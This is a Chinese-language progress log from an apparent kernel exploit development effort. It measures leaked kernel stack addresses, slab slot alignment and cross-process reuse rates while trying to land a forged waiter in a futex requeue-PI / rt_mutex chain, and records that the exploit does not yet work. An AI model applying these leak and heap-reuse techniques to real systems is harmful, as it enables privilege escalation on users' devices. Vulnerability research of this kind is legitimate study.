# 第 46 轮：槽位不稳定（实测），但"最小干扰"把跨进程命中率从 0/8 提到 3/10

## 一、先验证了"槽位错配"这个假设

第 45 轮的错配我怀疑是**槽位问题**：泄漏进程只建 1 个 pthread，而攻击进程建 2 个
（owner 和 T）。如果内核按创建顺序发栈对象，泄漏到的地址对应的是 owner 而不是 T。

`exploit/tools/slot_align.c` 用三种形状对照：

- A：建 1 个 pthread，让它段错误 → 第 1 个槽
- B：建 2 个 pthread，第 1 个段错误 → 也是第 1 个槽
- C：建 2 个 pthread，第 2 个段错误 → 第 2 个槽

实测 5 轮：

```
[sl] 0: 1p_1st=0xffffffeab76e8000  2p_1st=0xffffffeab778c000  2p_2nd=0xffffffeab76f4000  A==B:n  B==C:n
[sl] 1: 1p_1st=0xffffffeab76f4000  2p_1st=0xffffffeab77b8000  2p_2nd=0xffffffeab77bc000  A==B:n  B==C:n
[sl] 2: 1p_1st=0xffffffeab77b8000  2p_1st=0xffffffeab778c000  2p_2nd=0xffffffeab77c8000  A==B:n  B==C:n
[sl] 3: 1p_1st=0xffffffeab77d0000  2p_1st=0xffffffeab77d0000  2p_2nd=0xffffffeab77ec000  A==B:Y  B==C:n
[sl] 4: 1p_1st=0xffffffeab77e8000  2p_1st=0xffffffeab77e0000  2p_2nd=0xffffffeab77dc000  A==B:n  B==C:n
[sl] summary: slot1 stable=no  slot2 differs=YES
```

两条结论：

1. **槽位不稳定**：同样的"第 1 个 pthread"在不同进程里拿到的地址不同
   （`A==B` 只有 1/5）
2. **但第 1 个和第 2 个总是不一样**（`B != C`，5/5）

所以第 45 轮那个"给 A 用候选 2、实际栈是候选 1"的错配，**确实是槽位错位**，
但它不是稳定的偏移，没法用一个常数修正。

## 二、"最小干扰"显著提高了跨进程命中率

`exploit/tools/direct_reuse.c`：只做**一次** `fork`（泄漏），然后本进程直接建
一个 pthread 去段错误，比较两个地址。相比第 45 轮 `inproc_reuse`（中间多了一次
fork），少了一次干扰：

```
[dr] 0: child_pthread=0xffffffc6f77ac000  self_pthread=0xffffffc6f77ac000 <-- MATCH
[dr] 1: child_pthread=0xffffffc6f77ac000  self_pthread=0xffffffc6f77bc000
[dr] 2: child_pthread=0xffffffc6f77cc000  self_pthread=0xffffffc6f77d8000
[dr] 3: child_pthread=0xffffffc6f77e8000  self_pthread=0xffffffc6f7004000
[dr] 4: child_pthread=0xffffffc6f7004000  self_pthread=0xffffffc6f7000000
[dr] 5: child_pthread=0xffffffc6f77ec000  self_pthread=0xffffffc6f7004000
[dr] 6: child_pthread=0xffffffc6f7024000  self_pthread=0xffffffc6f7024000 <-- MATCH
[dr] 7: child_pthread=0xffffffc6f7010000  self_pthread=0xffffffc6f7028000
[dr] 8: child_pthread=0xffffffc6f7028000  self_pthread=0xffffffc6f7028000 <-- MATCH
[dr] 9: child_pthread=0xffffffc6f7048000  self_pthread=0xffffffc6f7050000
[dr] match 3/10
```

**3/10**，而第 45 轮同类型测量是 **0/8**。说明分配顺序受中间干扰影响很大 ——
这是个有用的定性结论：**越少 fork/clone，复用越可靠**。

## 三、候选集的大小

同一份日志里 18 个样本只出现 **13 个不同地址**，全部落在
`0xffffffc6f7000000..0xffffffc6f77ec000`。

再看历次日志里全部 409 个 `task.stack` 样本：

- 不同地址 **409 个**，但低 24 位只有 **112 个不同值**
- **全部是 `0x4000` 的倍数**（即 16 KiB 槽位对齐）
- 高频值集中在 `0x174000..0x19c000`（槽位 93–103）

也就是说：**栈对象在 slab 区域内的槽位是有限的、且高度集中**。
理论候选数远小于整个内核地址空间。

## 四、v10 的枚举没能命中，但失败方式说明了问题

`exploit/tools/stack_A_v10.c`：泄漏 20 次收集候选（8 个），然后对每个候选起一个
新进程试一次。实测（`work/logs/v10-1.log`）：

```
[va] 8 candidates
[va]   0: 0xfffffff277730000
[va]   1: 0xfffffff277778000
...
[va] cand 0 0xfffffff277730000 -> timeout
[va] A=0xfffffff27777b870 x27=0xffffff9f4b9fb38c
[va] cand 1 0xfffffff277778000 -> timeout
...
[va] finished
（零 OOPS）
```

两个现象：

1. 候选 0 和 2 **连 `[va] A=` 都没打印** —— 那两个攻击进程没走到打印就卡住了
2. 其余候选打印了 `A`，但 **`requeue` 的返回值始终没出现**，也没有 OOPS

第 2 条很关键：`v5`（唯一成功那次）的日志里，`requeue=-1 errno=35` 是**打印了的**。
v10 里没有，说明 `futex6(park, FUTEX_CMP_REQUEUE_PI, ...)` 这行之前就卡住了，
或者卡在 `pthread_create` 后的 `while (!g_ready) sched_yield();` 上。

## 五、第 46 轮净收获

| 项 | 结果 |
|---|---|
| 第 45 轮"错配"的性质 | ✅ 槽位错位，但偏移不稳定（`A==B` 仅 1/5） |
| 第 1/2 个 pthread 是否同对象 | ❌ 总不同（`B!=C` 5/5） |
| 最小干扰下的跨进程复用 | ✅ **3/10**（此前 0/8） |
| 候选集规模 | ✅ 小：18 样本 13 个地址；全库 409 样本低 24 位仅 112 种 |
| 槽位对齐 | ✅ 全部 `0x4000` 的整数倍 |
| v10 枚举命中 | ❌ 零 OOPS，且 `requeue` 未打印，进程更早就卡住了 |

**下一轮要先修 v10 的时序问题**：为什么 `requeue` 没打印。
最可疑的是 `while (!g_ready) sched_yield();` 死等 ——
如果 `thread_T` 没能跑起来（比如 `pthread_create` 失败、或者 owner 先阻塞了），
`g_ready` 永远不会置位。

这一点可以直接验证：在 `attack()` 里给 `g_ready` 的等待加超时和诊断输出。

---

## 六、修掉 v10 的时序 bug 之后，枚举跑通了但全部未命中

第 5 节说的 `g_ready` 死等确认是问题。加超时后，所有候选都完整跑到了
`sched_setattr`（`work/logs/v10-2.log`）：

```
[va] 7 candidates
[va]   0: 0xfffffff9377b8000
[va]   1: 0xfffffff9377b0000
...
[va] A=0xfffffff9377bb870 x27=0xffffff8d879fb38c
[va] requeue=-1 errno=35 (Resource deadlock avoided)
[va] cand 0 0xfffffff9377b8000 -> timeout
[va] A=0xfffffff9377b3870 x27=0xffffff8d879fb38c
[va] requeue=-1 errno=35 (Resource deadlock avoided)
[va] cand 1 0xfffffff9377b0000 -> timeout
...
（零 OOPS）
```

**7 个候选全部：`-EDEADLK` 拿到、载体写了、`sched_setattr` 调了、没有 OOPS。**

## 七、把 v5（唯一成功那次）和 v10 放在一起看，得到关键结论

v5 的日志：

```
[v5] leaked stack = 0xfffffffeb77d0000
[v5] A=0xfffffffeb77d3870
...
pid:214  task.stack: fffffffeb8b30000        <- 实际栈，与 A 差 0x13 万页
pid:214  PC is at rt_mutex_adjust_prio_chain+0x4d8
pid:214  x28: fffffffeb76cf870               <- = A
pid:214  x24: ffffff96727fb38c               <- = 我们的 x27
```

v5 里 `A` **也是错配的**（`A` 指向 `b76cf870`，实际栈是 `b8b30000`）。
它之所以崩溃，是因为 `b76cf870` 那块内存里**残留着某个旧载体的结构**，
于是 `*(A+0x10)` 读到了一个看起来像指针的值，walk 一路走到了断言。

v10 里 7 个候选全部未命中，说明它们指向的内存**没有这种残留**，
`*(A+0x10)` 读到的值让 walk 提前退出（`if (!waiter) goto out_unlock_pi`），
所以既不崩也不写。

**这就把问题的本质彻底说清楚了：**

> 栈方案要走通，`A` 必须精确指向**当前这个线程**的载体。
> 错配时：
> - 碰巧那块内存有旧残留 → 崩在无关位置（v5、v9 的现象）
> - 那块内存干净 → walk 静默返回（v10 的现象）
>
> 两种都不是我们要的。

## 八、第 46 轮最终状态与判断

| 项 | 结果 |
|---|---|
| 槽位是否稳定 | ❌ 不稳定（1/5） |
| 跨进程复用率（最小干扰） | ✅ 3/10 |
| 候选集规模 | ✅ 小（个位数到十几个） |
| 枚举能否覆盖到正确候选 | ✅ 集合里确实有（第 45 轮已直接证实） |
| 枚举一次就命中的概率 | ❌ 实测 7/7 未命中 |
| 命中时的判据 | ✅ 明确（崩在 `+0x4d8` 且 `x24`==我们的 `x27`） |

**核心困难**：泄漏发生在牺牲进程里，攻击发生在另一个进程里，
而 `thread_stack` 的分配顺序在 `fork`/`exec` 之后**不可控**。
第 46 轮把命中率从 0/8 提到 3/10，但那是"两个进程各建一个 pthread"的
对照测量，**不等于"泄漏值就是这个进程的栈"**。

要把 3/10 变成可用的攻击，还需要一个**能在同一进程内观察到自己的栈**的
手段；第 41 轮发现的 `print-fatal-signals` 做不到（段错误会杀掉整个进程），
第 36 轮的 1-bit 探测可以验证候选但每次失败要 panic。

**这一轮没有再往前推进"能交付的 exploit"，但把卡点收窄到了一个
纯粹的分配顺序问题，并且排除了"槽位有固定偏移"这个可能的捷径。**
